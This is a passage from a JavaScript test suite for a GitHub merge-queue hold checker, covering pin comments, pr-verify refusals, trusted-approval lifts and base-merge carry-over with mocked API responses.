  assert.match(linkHold(record(5, "refs"), "<!-- Refs: #5 -->", closes(), "o/r"), /it refs no issue/);
  assert.match(linkHold(record(5, "refs"), "Refs: #6\nRefs: #7", closes(), "o/r"), /it refs #6, #7, and the pass judged #5/);
  assert.match(linkHold(record(5, "refs"), "Refs: x/y#5", closes(), "o/r"), /it refs no issue/);
  assert.match(linkHold(record(5, "refs"), "Closes #5, #6", closes(5, 6), "o/r"), /it closes #5, #6, and the pass judged #5 \(refs\)/);
  const foreign = { number: 5, repository: { nameWithOwner: "x/y" } };
  assert.match(linkHold(record(5, "closes"), "Closes x/y#5", { totalCount: 1, nodes: [foreign] }, "o/r"), /it closes x\/y#5, and the pass judged #5/);
  assert.equal(linkHold(record(5, "closes"), "Closes x/y#5\nCloses #5", { totalCount: 2, nodes: [foreign, ...closes(5).nodes] }, "o/r"), null);
  assert.match(linkHold(record(5, "pull-request"), "", closes(), "o/r"), /kind 'pull-request'/);
  assert.match(linkHold(null, "Closes #5", closes(5), "o/r"), /record could not be read/);
  assert.match(linkHold({ linked_issues: [{ number: 5 }, { number: 6 }] }, "Closes #5", closes(5), "o/r"), /link changed/);
  assert.match(linkHold(record(5), "Closes #5", { totalCount: 11, nodes: [] }, "o/r"), /closing issues could not be read/);
});

test("changeOf reads a files line with and without its status", () => {
  assert.deepEqual(changeOf(["a.md", null, "modified"]), { path: "a.md", previous: null, status: "modified" });
  assert.deepEqual(changeOf(["b.md", "a.md", "renamed"]), { path: "b.md", previous: "a.md", status: "renamed" });
  assert.deepEqual(changeOf(["b.md", "a.md"]), { path: "b.md", previous: "a.md", status: null });
  assert.deepEqual(changeOf(["a.md"]), { path: "a.md", previous: null, status: null });
  assert.throws(() => changeOf("a.md"), /does not read/);
});

const PASS_RUN = {
  id: 11,
  path: ".github/workflows/pr-verify.yml",
  event: "workflow_run",
  head_branch: "main",
  repository: { full_name: REPO },
  head_repository: { full_name: REPO },
  status: "completed",
  conclusion: "success",
};
const QUEUE_PASS = { name: `pr-verify-99-${HEAD}-pass`, verdict: "pass", runId: 11, run: PASS_RUN };
const QUEUE_LINK = { record: { linked_issues: [{ number: 40 }], spec_kind: "closes" }, closing: { totalCount: 1, nodes: [{ number: 40, repository: { nameWithOwner: REPO } }] } };
const report = (refusal, extra = {}) => ({ refusal, head: HEAD, detail: refusal ? "why" : null, ...extra });
const queued = (evidence, reviews = []) => ci(["docs/a.md"], { reviews, queue: { verdicts: [QUEUE_PASS], link: QUEUE_LINK, evidence } });

test("evidenceHold holds the reader's FAIL classes, an unreadable or too-old pull request, and a refusal it does not know", () => {
  for (const refusal of [null, "verify:missing", "verify:spec-changed", "verify:untrusted-spec"]) {
    assert.equal(evidenceHold(report(refusal), HEAD), null, String(refusal));
  }
  for (const refusal of ["verify:fail", "verify:earlier-fail", "verify:repeated-fail", "verify:unreadable", "verify:too-old", "verify:something-new"]) {
    assert.equal(evidenceHold(report(refusal), HEAD), `pr-verify's reader refuses this head (${refusal}: why)`, refusal);
  }
  assert.equal(evidenceHold(report("verify:fail", { detail: null }), HEAD), "pr-verify's reader refuses this head (verify:fail)");
});

test("evidenceHold holds a report it cannot read, or one for another head", () => {
  const unread = "its pr-verify FAILs could not be read";
  for (const bad of [null, [], "x", {}, { head: HEAD }, { refusal: 1, head: HEAD }, report(null, { head: OLD }), report(null, { head: undefined })]) {
    assert.equal(evidenceHold(bad, HEAD), unread, JSON.stringify(bad));
  }
});

const pinRow = (sha, at) => ({ id: 3, node_id: "IC_7", user: { login: "melodic-automation-lanes[bot]", id: 9, type: "Bot" }, body: `<!-- babysit-merge-pin sha=${sha} rung=C2 -->\nArmed.`, created_at: at, author_association: "NONE" });
const PIN_HELD = /^::error::#99: its head is not fedcba9876543210fedcba9876543210fedcba98, the head the lanes App pinned when it armed auto-merge, so the arm's checks never judged this head;/m;

test("in the merge queue, a lane push after the arm holds the pushed head the pin does not name", async () => {
  const pushed = await queued(report(null), [pinRow(HEAD, "2026-10-23T09:00:00Z"), pinRow(OLD, "2026-10-23T10:00:00Z")]);
  assert.equal(pushed.code, 1, pushed.out);
  assert.match(pushed.out, PIN_HELD);
  for (const reviews of [[pinRow(OLD, "2026-10-23T09:00:00Z"), pinRow(HEAD, "2026-10-23T10:00:00Z")], []]) {
    const through = await queued(report(null), reviews);
    assert.equal(through.code, 0, through.out);
  }
  const forged = await queued(report(null), [{ ...pinRow(OLD, "2026-10-23T10:00:00Z"), user: { login: "someone", id: 8, type: "User" } }]);
  assert.equal(forged.code, 0, forged.out);
});

test("in the merge queue, a trusted approval of the pushed head lifts the pin hold, and outside the queue it never holds", async () => {
  const lifted = await queued(report(null), [pinRow(OLD, "2026-10-23T10:00:00Z"), approve]);
  assert.equal(lifted.code, 0, lifted.out);
  assert.match(lifted.out, /^#99: no pin hold: owner-person approved this head/m);
  const event = await ci(["docs/a.md"], { reviews: [pinRow(OLD, "2026-10-23T10:00:00Z")] });
  assert.equal(event.code, 0, event.out);
  assert.doesNotMatch(event.out, PIN_HELD);
});

const PIN_EDITED = /^::error::#99: the lanes App's newest pin comment was edited, or its edit time did not read, so the head its arm judged does not read;/m;

test("in the merge queue, an edited pin holds even when it names the head", async () => {
  const pinned = [pinRow(HEAD, "2026-10-23T10:00:00Z")];
  const edited = await ci(["docs/a.md"], { reviews: pinned, options: { node: { lastEditedAt: "2026-10-23T11:00:00Z" } }, queue: { verdicts: [QUEUE_PASS], link: QUEUE_LINK, evidence: report(null) } });
  assert.equal(edited.code, 1, edited.out);
  assert.match(edited.out, PIN_EDITED);
  for (const options of [{ fail: "edited" }, { node: null }, { node: {} }]) {
    const unread = await ci(["docs/a.md"], { reviews: pinned, options, queue: { verdicts: [QUEUE_PASS], link: QUEUE_LINK, evidence: report(null) } });
    assert.equal(unread.code, 1, `${JSON.stringify(options)}: ${unread.out}`);
    assert.match(unread.out, PIN_EDITED);
  }
  const lifted = await ci(["docs/a.md"], { reviews: [...pinned, approve], options: { node: { lastEditedAt: "2026-10-23T11:00:00Z" } }, queue: { verdicts: [QUEUE_PASS], link: QUEUE_LINK, evidence: report(null) } });
  assert.equal(lifted.code, 0, lifted.out);
});

test("pinHold reads the lanes App's newest pin", async () => {
  const items = (...rows) => rows.map((row) => ({ ...fromRest(row), lastEditedAt: null }));
  assert.equal(pinHold(items(), HEAD), null);
  assert.equal(pinHold(items(pinRow(HEAD, "2026-10-23T10:00:00Z")), HEAD), null);
  assert.match(pinHold(items(pinRow(HEAD, "2026-10-23T09:00:00Z"), pinRow(OLD, "2026-10-23T10:00:00Z")), HEAD), /^its head is not fedcba98/);
  const pin = fromRest(pinRow(HEAD, "2026-10-23T10:00:00Z"));
  assert.match(pinHold([{ ...pin, lastEditedAt: "2026-10-23T11:00:00Z" }], HEAD), /^the lanes App's newest pin comment was edited/);
  assert.match(pinHold([pin], HEAD), /^the lanes App's newest pin comment was edited/);
  const asked = [];
  const github = async (method, path, body) => {
    asked.push([method, path, body.query === COMMENT_EDITED_QUERY, body.variables]);
    return { data: { node: { lastEditedAt: null } } };
  };
  const older = { ...fromRest(pinRow(OLD, "2026-10-23T09:00:00Z")), nodeId: "IC_6" };
  const read = await withPinEdit(github, [older, pin]);
  assert.deepEqual(asked, [["POST", "/graphql", true, { id: "IC_7" }]]);
  assert.equal(pinHold(read, HEAD), null);
  assert.equal("lastEditedAt" in read[0], false);
  assert.equal(PIN_RE.exec(`<!-- babysit-merge-pin sha=${HEAD} -->`)[1], HEAD);
});

test("a lanes App unpin ends the pin only on a pull request that is not the lanes App's", async () => {
  const unpinRow = { ...pinRow(HEAD, "2026-10-23T10:00:00Z"), node_id: "IC_8", body: `<!-- babysit-merge-unpin sha=${HEAD} -->\nUnpinned.` };
  const items = [pinRow(OLD, "2026-10-23T09:00:00Z"), unpinRow].map((row) => ({ ...fromRest(row), lastEditedAt: null }));
  assert.match(pinHold(items, HEAD) ?? "", /^its head is not fedcba98/, "on the lanes App's own pull request the unpin is ignored and the old pin holds the moved head");
  assert.equal(pinHold(items, HEAD, { unpins: true }), null, "on a trusted person's pull request the newest unpin ends the pin");
  const asked = [];
  const github = async (method, path, body) => {
    asked.push(body.variables.id);
    return { data: { node: { lastEditedAt: null } } };
  };
  const unread = items.map(({ lastEditedAt, ...item }) => item);
  assert.match(pinHold(await withPinEdit(github, unread), HEAD) ?? "", /^its head is not fedcba98/, "the lanes App path reads the edit time of the pin it judges");
  assert.equal(pinHold(await withPinEdit(github, unread, { unpins: true }), HEAD, { unpins: true }), null, "the trusted path reads the edit time of the unpin it judges");
  assert.deepEqual(asked, ["IC_7", "IC_8"], "each path reads the edit time of the record it judges");
  const queuedRun = await queued(report(null), [pinRow(OLD, "2026-10-23T09:00:00Z"), unpinRow]);
  assert.equal(queuedRun.code, 1, queuedRun.out);
  assert.match(queuedRun.out, PIN_HELD, "the lanes App's queued pull request with a newer unpin is still held on its older pin");
});

test("in the merge queue, a reader with no FAIL hold lets a passed head through", async () => {
  const { code, out } = await queued(report(null));
  assert.equal(code, 0, out);
  assert.match(out, /^#99: no pr-verify FAIL hold: the reader allows this head\.$/m);
  assert.match(out, /^#99: no verifier hold: pr-verify passed this head\.$/m);
});

const LANES_USER = { login: "melodic-automation-lanes[bot]", id: 9, type: "Bot" };

test("baselineOnly allows the lanes App's pull request whose files are exactly the configured baseline file", () => {
  const { baselineOnly } = holdsModule;
  assert.equal(baselineOnly(LANES_USER, [BASELINE], 9, BASELINE), true);
  assert.equal(baselineOnly(LANES_USER, [BASELINE], "9", BASELINE), true);
  for (const files of [[BASELINE, "docs/a.md"], ["docs/a.md", BASELINE], [BASELINE, "docs/upstream/old.json"], ["docs/upstream/claude-code.md"], [], null, [BASELINE.toUpperCase()]]) {
    assert.equal(baselineOnly(LANES_USER, files, 9, BASELINE), false, JSON.stringify(files));
  }
  for (const file of [undefined, null, "", 7]) {
    assert.equal(baselineOnly(LANES_USER, [BASELINE], 9, file), false, String(file));
  }
  for (const [author, appId] of [
    [{ ...LANES_USER, type: "User" }, 9],
    [{ ...LANES_USER, login: "melodic-agent[bot]" }, 9],
    [{ ...LANES_USER, id: 10 }, 9],
    [{ login: "owner-person", id: 5, type: "User" }, 9],
    [LANES_USER, undefined],
    [LANES_USER, ""],
    [null, 9],
  ]) {
    assert.equal(baselineOnly(author, [BASELINE], appId, BASELINE), false, JSON.stringify([author, appId]));
  }
});

test("in the merge queue, the lanes App's configured baseline file needs no verifier pass or link", async () => {
  const lanes = { user: LANES_USER };
  const passed = await ci([BASELINE], { body: "No related issue: baseline.", pull: lanes, queue: { verdicts: [], link: { record: null, closing: { totalCount: 0, nodes: [] } }, evidence: report("verify:missing") } });
  assert.equal(passed.code, 0, passed.out);
  assert.match(passed.out, /^#99: no verifier hold: the lanes App's pull request changes only docs\/upstream\/baseline\.json \(merge\.baseline-file\)/m);
  assert.match(passed.out, /^#99: no pr-verify FAIL hold: the lanes App's pull request changes only/m);
  for (const [files, pull, baselineFile] of [
    [[BASELINE, "docs/a.md"], lanes, BASELINE],
    [[[BASELINE, "docs/upstream/old.json", "renamed"]], lanes, BASELINE],
    [[BASELINE], { user: { login: "owner-person", id: 5, type: "User" } }, BASELINE],
    [[BASELINE], { user: { ...LANES_USER, id: 10 } }, BASELINE],
    [[BASELINE], undefined, BASELINE],
    [[BASELINE], lanes, null],
    [[BASELINE], lanes, ""],
    [[BASELINE], lanes, "docs/upstream/other.json"],
  ]) {
    const held = await ci(files, { body: "No related issue: baseline.", pull, baselineFile, queue: { verdicts: [], link: { record: null, closing: { totalCount: 0, nodes: [] } }, evidence: report("verify:missing") } });
    assert.equal(held.code, 1, `${JSON.stringify([files, pull, baselineFile])}: ${held.out}`);
    assert.match(held.out, /^::error title=pr-verify hold::#99: pr-verify's reader refuses this head's pass \(verify:missing\)/m);
    assert.doesNotMatch(held.out, /changes only docs\/upstream/);
  }
  const veto = { user: { login: "owner-person", id: 5, type: "User" }, body: "do not merge", created_at: "2026-10-23T11:00:00Z", author_association: "OWNER" };
  const commented = await ci([BASELINE], { pull: lanes, reviews: [veto], queue: { verdicts: [], link: { record: null, closing: { totalCount: 0, nodes: [] } }, evidence: report(null) } });
  assert.equal(commented.code, 0, commented.out);
  assert.match(commented.out, /^#99: no member veto and no hold path\.$/m);
});

test("in the merge queue, a pass the linked issue changed after holds until pr-verify judges the head again", async () => {
  const { code, out } = await queued(report("verify:spec-changed"));
  assert.equal(code, 1, out);
  assert.match(out, /^#99: no pr-verify FAIL hold: the reader refuses this head only on its pass \(verify:spec-changed\)\.$/m);
  assert.match(out, /#99: pr-verify's pass on this head is stale \(verify:spec-changed\): its linked issue changed after pr-verify judged it; wait for pr-verify to pass it/);
  for (const refusal of ["verify:missing", "verify:untrusted-spec"]) {
    const read = await queued(report(refusal));
    assert.equal(read.code, 0, `${refusal}: ${read.out}`);
  }
});

test("in the merge queue, a pass refusal with no pass names read holds on that refusal, not on a missing pass", async () => {
  const refused = await ci(["docs/a.md"], { queue: { verdicts: [], link: QUEUE_LINK, evidence: report("verify:untrusted-spec") } });
  assert.equal(refused.code, 1, refused.out);
  assert.match(refused.out, /#99: pr-verify's reader refuses this head's pass \(verify:untrusted-spec\); wait for pr-verify to pass it/);
  assert.doesNotMatch(refused.out, /pr-verify has not passed this head/);
  const stale = await ci(["docs/a.md"], { queue: { verdicts: [], link: QUEUE_LINK, evidence: report("verify:spec-changed") } });
  assert.match(stale.out, /pr-verify's pass on this head is stale \(verify:spec-changed\)/);
  for (const evidence of [report(null), report("verify:spec-changed", { head: OLD }), report("verify:fail")]) {
    const missing = await ci(["docs/a.md"], { queue: { verdicts: [], link: QUEUE_LINK, evidence } });
    assert.equal(missing.code, 1, missing.out);
    assert.match(missing.out, /pr-verify has not passed this head/);
    assert.doesNotMatch(missing.out, /refuses this head's pass/);
  }
  assert.equal(passRefusalOf(report("verify:missing"), HEAD), "verify:missing");
  assert.equal(passRefusalOf(report("verify:fail"), HEAD), null);
  assert.equal(passRefusalOf(report(null), HEAD), null);
  assert.equal(passRefusalOf(null, HEAD), null);
});

test("in the merge queue, a FAIL the reader counts holds a passed head", async () => {
  const { code, out } = await queued(report("verify:fail", { detail: "fails at the head" }));
  assert.equal(code, 1, out);
  assert.match(out, /::error title=pr-verify hold::#99: pr-verify's reader refuses this head \(verify:fail: fails at the head\); push a new head/);
  assert.doesNotMatch(out, /no pr-verify FAIL hold/);
  assert.doesNotMatch(out, /^::error::/m);
  assert.match(out, /^#99: no member veto and no hold path\.$/m);
});

test("in the merge queue, the reader's verify:unreadable is a pr-verify hold beside a body hold", async () => {
  const { code, out } = await queued(report("verify:unreadable", { detail: "1 whole listing never held" }));
  assert.equal(code, 1, out);
  assert.match(out, /^::error title=pr-verify hold::#99: pr-verify's reader refuses this head \(verify:unreadable: 1 whole listing never held\)/m);
  assert.doesNotMatch(out, /^::error::/m);
});

test("in the merge queue, a trusted approval of the head lifts a FAIL hold", async () => {
  const { code, out } = await queued(report("verify:repeated-fail"), [approve]);
  assert.equal(code, 0, out);
  assert.match(out, /^#99: no pr-verify FAIL hold: owner-person approved this head, which lifts 'pr-verify's reader refuses this head \(verify:repeated-fail: why\)'\.$/m);
});

test("with merge.verify-approval-lift off, a trusted approval of the head lifts no FAIL or verifier hold, and says so", async () => {
  const switches = { PATH_HOLDS: "true", PIN_HOLDS: "true" };
  const fail = { head: HEAD, refusal: "verify:fail", detail: "criterion 2 unmet" };
  const held = await ci(["docs/a.md"], { reviews: [approve], queue: { verdicts: [QUEUE_PASS], link: QUEUE_LINK, evidence: fail }, switches });
  assert.equal(held.code, 1, held.out);
  assert.match(held.out, /^::error title=pr-verify hold::#99: pr-verify's reader refuses this head \(verify:fail: criterion 2 unmet\); push a new head for pr-verify to judge, after which enable-auto-merge arms it again, then re-queue\.$/m);
  assert.match(held.out, /^#99: approval lifts are off \(merge\.verify-approval-lift\), so owner-person's approval of this head lifts nothing: pr-verify's reader refuses this head/m);
  assert.doesNotMatch(held.out, /which lifts/);
  const unverified = await ci(["docs/a.md"], { reviews: [approve], queue: { verdicts: [], link: QUEUE_LINK, evidence: { head: HEAD, refusal: null } }, switches });
  assert.equal(unverified.code, 1, unverified.out);
  assert.match(unverified.out, /^::error title=pr-verify hold::#99: pr-verify has not passed this head; wait for pr-verify to pass it, after which enable-auto-merge arms it again, then re-queue\.$/m);
  const lifted = await ci(["docs/a.md"], { reviews: [approve], queue: { verdicts: [QUEUE_PASS], link: QUEUE_LINK, evidence: fail } });
  assert.equal(lifted.code, 0, `on, the approval lifts as before: ${lifted.out}`);
});

test("with merge.pin-hold off, a lanes App pin that names another head holds nothing and is logged", async () => {
  const pin = { id: 3, user: { login: "melodic-automation-lanes[bot]", id: 9, type: "Bot" }, created_at: "2026-10-23T09:00:00Z", body: `<!-- babysit-merge-pin sha=${"b".repeat(40)} -->` };
  const queue = { verdicts: [QUEUE_PASS], link: QUEUE_LINK, evidence: { head: HEAD, refusal: null } };
  const off = await ci(["docs/a.md"], { reviews: [pin], queue, switches: { PATH_HOLDS: "true", VERIFY_APPROVAL_LIFT: "true" } });
  assert.equal(off.code, 0, off.out);
  assert.match(off.out, /^#99: pin holds are off \(merge\.pin-hold\), so nothing holds it for this: /m);
  const on = await ci(["docs/a.md"], { reviews: [pin], queue });
  assert.equal(on.code, 1, on.out);
});

test("in the merge queue, an approval of another head lifts no FAIL hold", async () => {
  const { code, out } = await queued(report("verify:earlier-fail"), [{ ...approve, commit_id: OLD }]);
  assert.equal(code, 1, out);
  assert.match(out, /verify:earlier-fail.*arms it again, or an approving review of this head by a person on the trusted-actor list lifts it, then re-queue\.$/m);
});

test("in the merge queue, a missing or unreadable reader report holds", async () => {
  for (const evidence of [undefined, "", "not json", JSON.stringify(report(null, { head: OLD }))]) {
    const { code, out } = await queued(evidence);
    assert.equal(code, 1, `${evidence}: ${out}`);
    assert.match(out, /::error title=pr-verify hold::#99: its pr-verify FAILs could not be read/, String(evidence));
  }
});

const HELD = ".github/actions/request-lane-token/live-config.test.mjs";
const HELD_PATCH = { filename: HELD, status: "modified", patch: "@@ -1 +1 @@\n-a\n+b" };
const OTHER_HELD = { filename: ".github/actions/request-lane-token/other.test.mjs", status: "modified", patch: "@@ -1 +1 @@\n-c\n+d" };
const HELPER = { filename: "scripts/helper.sh", status: "modified", patch: "@@ -1 +1 @@\n-x\n+y" };
const APPROVED_AT = "2026-10-27T23:26:14Z";
const OTHER = "7".repeat(40);
const TIP = "3".repeat(40);
const review = (state, commit, at = APPROVED_AT, id = 5, type = "User") => ({ id: 41, user: { login: id === 5 ? "owner-person" : "someone", id, type }, state, commit_id: commit, submitted_at: at });
const MB_OLD = "1".repeat(40);
const MB_HEAD = "2".repeat(40);
const merged = (files) => ({ files, merge_base_commit: { sha: MB_HEAD }, commits: [{ sha: OLD, parents: [{ sha: MAIN }] }, { sha: HEAD, parents: [{ sha: OLD }, { sha: MAIN }] }], total_commits: 2 });
const atOld = (files = [HELD_PATCH]) => ({ files, merge_base_commit: { sha: MB_OLD }, commits: [{ sha: OLD, parents: [{ sha: MAIN }] }], total_commits: 1 });
const BASE_DOC = { filename: "docs/base.md", status: "modified", patch: "@@ -1 +1 @@\n-p\n+q" };
const brought = (files = [BASE_DOC], extra = {}) => ({ status: "ahead", behind_by: 0, files, commits: [{ sha: MAIN }, { sha: HEAD }], total_commits: 2, ...extra });
const baseRange = (files = [BASE_DOC], extra = {}) => ({ status: "ahead", behind_by: 0, files, commits: [{ sha: MB_HEAD }], total_commits: 1, ...extra });
const ranges = (merges = brought(), based = baseRange()) => ({ [`${OLD}...${HEAD}`]: merges, [`${MB_OLD}...${MB_HEAD}`]: based });
const UNGATED_CARRIES = new Set([
  "a base that changed a file the merges did not bring",
  "a crafted merge whose second parent the base does not hold",
  "a history longer than the compare lists",
  "a merge after which the base holds one of the approved head's files",
  "a merge of a branch other than the base",
  "a merge whose parents are not commit objects",
  "a non-merge commit after the approval",
]);
const treeOf = (entries, extra = {}) => ({ truncated: false, tree: entries.map(([path, mode = "100644"]) => ({ path, mode, type: "blob", sha: "b".repeat(40) })), ...extra });
const FILES_AT = [["docs/base.md"], [".github/actions/collect-base-activity/collect-base-activity.test.mjs"], [".github/actions/request-lane-token/live-config.test.mjs"], ["scripts/helper.sh"], ["scripts/lib.mjs"]];
const trees = (head = treeOf(FILES_AT), base = treeOf(FILES_AT)) => ({ [HEAD]: head, [MB_HEAD]: base });
function liftDiffAnswer(path, diffs) {
  const [, from, head] = /^\/repos\/owner\/repo\/compare\/([0-9a-f]{40})\.\.\.([0-9a-f]{40})$/.exec(path) ?? [];
  const key = from === TIP ? head : `${from}...${head}`;
  if (key in diffs) return diffs[key];
  throw new Error(`unexpected diff read ${path}`);
}

function liftPagedListAnswer(ctx, path) {
  if (path.startsWith("/repos/owner/repo/pulls/99/reviews?")) return { hit: true, value: path.endsWith("page=1") ? ctx.reviews : [] };
  if (path.startsWith("/repos/owner/repo/issues/99/events?")) return { hit: true, value: path.endsWith("page=1") ? ctx.events : [] };
  if (path.startsWith("/repos/owner/repo/issues/99/timeline?")) return { hit: true, value: path.endsWith("page=1") ? ctx.timeline : [] };
  if (path === "/repos/owner/repo/activity?ref=refs%2Fheads%2Ffix%2Fcost&direction=desc&per_page=100") return { hit: true, value: ctx.activity };
  return { hit: false };
}

function liftStaticAnswer(ctx, path) {
  if (path === "/repos/owner/repo/pulls/99") {
    return { hit: true, value: { head: { sha: HEAD, ref: "fix/cost", repo: { full_name: ctx.fork ? "someone/repo" : REPO } }, base: { ref: ctx.base }, changed_files: ctx.changed ?? ctx.compares[HEAD]?.files?.length } };
  }
  if (path === "/repos/owner/repo") {
    if (ctx.defaultBranch === null) throw new Error("the repository did not read");
    return { hit: true, value: { full_name: REPO, default_branch: ctx.defaultBranch } };
  }
  if (path === `/repos/owner/repo/git/ref/heads/${ctx.base}`) {
    return { hit: true, value: { ref: `refs/heads/${ctx.base}`, object: { type: "commit", sha: ctx.tip } } };
  }
  const tree = /^\/repos\/owner\/repo\/git\/trees\/([0-9a-f]{40})\?recursive=1$/.exec(path);
  if (tree && tree[1] in ctx.modes) return { hit: true, value: ctx.modes[tree[1]] };
  return liftPagedListAnswer(ctx, path);
}

function liftCompareAnswer(ctx, path, page) {
  const cut = (answer) =>
    Array.isArray(answer?.commits) ? { ...answer, commits: page ? answer.commits.slice((page - 1) * 100, page * 100) : answer.commits.slice(0, 250) } : answer;
  const parent = new RegExp(`^/repos/owner/repo/compare/([0-9a-f]{40})\\.\\.\\.${TIP}$`).exec(path);
  if (parent) return { status: ctx.bases[parent[1]] ?? "diverged" };
  const compare = new RegExp(`^/repos/owner/repo/compare/${TIP}\\.\\.\\.([0-9a-f]{40})$`).exec(path);
  if (compare && compare[1] in ctx.compares) return cut(ctx.compares[compare[1]]);
  const range = /^\/repos\/owner\/repo\/compare\/([0-9a-f]{40}\.\.\.[0-9a-f]{40})$/.exec(path);
  if (range && range[1] in ctx.across) return cut(ctx.across[range[1]]);
  throw new Error(`unexpected read ${path}`);
}

const liftWorld = (ctx = {}) => {
  const opts = {
    reviews: [review("APPROVED", OLD)],
    compares: { [OLD]: atOld(), [HEAD]: merged([HELD_PATCH]) },
    across: ranges(),
    modes: trees(),
    base: "main",
    defaultBranch: "main",
    fork: false,
    timeline: [],
    bases: { [MAIN]: "ahead" },
    tip: TIP,
    changed: null,
    events: [],
    activity: [push(HEAD, "2026-10-27T23:32:00Z"), push(OLD, "2026-10-27T23:00:00Z")],
    fail: "",
    diffs: {},
    ...ctx,
  };
  const reads = [];
  const github = async (method, path, _body, headers = {}) => {
    reads.push(headers.Accept === DIFF ? `diff ${path}` : path);
    assert.equal(method, "GET");
    if (opts.fail && path.includes(opts.fail)) throw new Error(`${opts.fail} failed`);
    if (headers.Accept === DIFF) return liftDiffAnswer(path, opts.diffs);
    const paged = /^(\/repos\/owner\/repo\/compare\/[^?]+)\?per_page=100&page=([0-9]+)$/.exec(path);
    const page = paged ? Number(paged[2]) : 0;
    const targetPath = paged ? paged[1] : path;
    const hit = liftStaticAnswer(opts, targetPath);
    if (hit.hit) return hit.value;
    return liftCompareAnswer(opts, targetPath, page);
  };
  return { github, reads };
};
async function lifting(world, { files = [HELD], reviews = [], queue = false } = {}) {
  const dir = tempDir("merge-holds-lift-");
  writeFileSync(join(dir, "body"), "Closes #40");
  writeFileSync(join(dir, "discussion"), reviews.map((row) => JSON.stringify(row)).join("\n"));
  writeFileSync(join(dir, "actors"), JSON.stringify({ actors: [{ kind: "human", login: "owner-person", id: 5 }] }));
  writeFileSync(join(dir, "files"), files.map((path) => JSON.stringify([path])).join("\n"));
  writeFileSync(join(dir, "denied"), "[]");
  const argv = ["99", ...["body", "discussion", "files", "denied", "actors"].map((name) => join(dir, name)), HEAD];
  if (queue) {
    writeFileSync(join(dir, "verdicts"), "");
    writeFileSync(join(dir, "link"), "null");
    argv.push(join(dir, "verdicts"), join(dir, "link"));
  }
  const lines = [];
  const log = console.log;
  console.log = (line) => lines.push(line);
  try {
    const code = await main(argv, { env: { GITHUB_REPOSITORY: REPO, BASE_SHA: BASE, ...SWITCHES_ON }, github: world.github });
    return { code, out: lines.join("\n") };
  } finally {
    console.log = log;
  }
}
const HOLD_REASON = /it changes \.github\/actions\/request-lane-token\/live-config\.test\.mjs, a hold path; an approving review of this head by a person on the trusted-actor list lifts it/;

test("an approval of an earlier head lifts a hold path over a later base merge, read against the base's tip commit", async () => {
  for (const [name, compares] of Object.entries({
    "a base merge": { [OLD]: atOld(), [HEAD]: merged([HELD_PATCH]) },
    "a base merge with a non-hold file in the net change": { [OLD]: atOld([HELD_PATCH, HELPER]), [HEAD]: merged([HELPER, HELD_PATCH]) },
  })) {
    const world = liftWorld({ compares });
    const run = await lifting(world);
    assert.equal(run.code, 0, `${name}: ${run.out}`);
    assert.match(run.out, /owner-person approved an earlier head whose every change since is a base merge, which lifts its hold path/, name);
    assert.equal(world.reads.filter((path) => path.includes("/git/ref/")).length, 1, name);
    assert.ok(world.reads.includes(`/repos/owner/repo/compare/${TIP}...${OLD}`) && world.reads.includes(`/repos/owner/repo/compare/${MAIN}...${TIP}`), world.reads.join(" "));
    assert.ok(!world.reads.some((path) => /\/compare\/(main\.\.\.|.*\.\.\.main$)/.test(path)), world.reads.join(" "));
  }
});

test("an approval carries over a base merge whose compares list 300 files, judged on their two diffs", async () => {
  const humans = new Set([5]);
  const capped = (diffs) => liftWorld({ compares: { [OLD]: atOld(LISTED.files), [HEAD]: merged(LISTED.files) }, across: {}, changed: 301, diffs });
  const same = capped({ [OLD]: DIFF_TEXT, [HEAD]: DIFF_TEXT });
  assert.deepEqual(await holdsModule.liftersOf(same.github, REPO, 99, HEAD, humans, undefined, { mainTip: TIP }), { lifters: ["owner-person"] });
  assert.ok(same.reads.includes(`diff /repos/owner/repo/compare/${TIP}...${OLD}`) && same.reads.includes(`diff /repos/owner/repo/compare/${TIP}...${HEAD}`), same.reads.join(" "));
  const evil = capped({ [OLD]: DIFF_TEXT, [HEAD]: bumped(DIFF_TEXT) });
  assert.deepEqual(await holdsModule.liftersOf(evil.github, REPO, 99, HEAD, humans, undefined, { mainTip: TIP }), { lifters: [] }, "a merge that changes one line");
  const short = liftWorld({ compares: { [OLD]: atOld(LISTED.files), [HEAD]: merged(LISTED.files) }, across: {}, changed: 302, diffs: { [OLD]: DIFF_TEXT, [HEAD]: DIFF_TEXT } });
  assert.deepEqual(await holdsModule.liftersOf(short.github, REPO, 99, HEAD, humans, undefined, { mainTip: TIP }), { lifters: [] }, "a diff naming fewer files than the pull request changes");
});

test("an approval carries over a base merge whose ranges run past 250 commits, read in pages, and a page cut short carries nothing", async () => {
  const humans = new Set([5]);
  const branch = chain(259, MAIN).map((commit, at) => (at === 258 ? { ...commit, sha: OLD } : commit));
  const then = { ...atOld(), commits: branch, total_commits: 259 };
  const now = { ...merged([HELD_PATCH]), commits: [...branch, { sha: HEAD, parents: [{ sha: OLD }, { sha: MAIN }] }], total_commits: 260 };
  const lifts = (compares) => holdsModule.liftersOf(liftWorld({ compares }).github, REPO, 99, HEAD, humans, undefined, { mainTip: TIP });
  assert.deepEqual(await lifts({ [OLD]: then, [HEAD]: now }), { lifters: ["owner-person"] });
  assert.deepEqual(await lifts({ [OLD]: then, [HEAD]: { ...now, total_commits: 261 } }), { lifters: [] }, "a page shorter than total_commits");
});

test("the exact carry judges merges past 300 files on the two ranges' diffs, and fails closed on a diff that differs or does not read", async () => {
  const humans = new Set([5]);
  const paths = diffFiles(DIFF_TEXT).flatMap((f) => (f.status === "removed" ? [] : [[f.filename]]));
  const wide = (diffs) =>
    liftWorld({
      ...REPLAY,
      across: ranges(brought(LISTED.files, { commits: [...chain(259, MAIN), { sha: HEAD }], total_commits: 260 }), baseRange(LISTED.files)),
      modes: trees(treeOf(paths), treeOf(paths)),
      diffs,
    });
  const lifts = (world) => holdsModule.liftersOf(world.github, REPO, 99, HEAD, humans, undefined, { mainTip: TIP });
  const same = wide({ [`${OLD}...${HEAD}`]: DIFF_TEXT, [`${MB_OLD}...${MB_HEAD}`]: DIFF_TEXT });
  assert.deepEqual(await lifts(same), { lifters: ["owner-person"] });
  assert.ok(same.reads.includes(`diff /repos/owner/repo/compare/${OLD}...${HEAD}`), same.reads.join(" "));
  assert.deepEqual(await lifts(wide({ [`${OLD}...${HEAD}`]: DIFF_TEXT, [`${MB_OLD}...${MB_HEAD}`]: bumped(DIFF_TEXT) })), { lifters: [] }, "one changed line");
  assert.deepEqual(await lifts(wide({ [`${OLD}...${HEAD}`]: DIFF_TEXT })), { lifters: [] }, "a diff that does not read");
  const short = cutShort(DIFF_TEXT, 2);
